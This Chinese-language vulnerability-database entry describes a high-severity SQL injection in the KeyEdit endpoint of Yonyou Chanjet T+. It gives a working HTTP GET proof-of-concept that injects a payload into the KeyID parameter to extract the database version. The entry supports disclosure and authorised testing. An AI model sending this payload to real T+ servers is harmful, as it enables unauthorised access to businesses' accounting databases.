---
title: 用友畅捷通T+ KeyEdit接口 SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 畅捷通T+
published: '2024-05-08'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/2fa50f41-39f9-4690-a598-d0a11e1c4ae5
biupoc_url: https://poc.biu.life/ti/u0aKrghPxrHOd2sVsc2pic_luLmnSPdbFGfQTFFDMbGWlELCX5qT2UrmpLJl9loHwckCZZbdfTV6dOwL9m0yGv5m-5lu0Duithk
references:
- https://stack.chaitin.com/vuldb/detail/2fa50f41-39f9-4690-a598-d0a11e1c4ae5
---

# 用友畅捷通T+ KeyEdit接口 SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/u0aKrghPxrHOd2sVsc2pic_luLmnSPdbFGfQTFFDMbGWlELCX5qT2UrmpLJl9loHwckCZZbdfTV6dOwL9m0yGv5m-5lu0Duithk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：畅捷通T+
- **收录日期**：2024-05-08
- **PoC 状态**：Public

## 描述

用友畅捷通T+ KeyEdit接口SQL注入漏洞

## PoC

```http
GET /tplus/UFAQD/keyEdit.aspx?KeyID=222%27%20and%201=(select%20@@version)%20--&preload=1 HTTP/1.1
```

独立文件：[`pocs/2024/2024_用友畅捷通t-keyedit接口-sql注入漏洞.http`](../../pocs/2024/2024_用友畅捷通t-keyedit接口-sql注入漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/2fa50f41-39f9-4690-a598-d0a11e1c4ae5
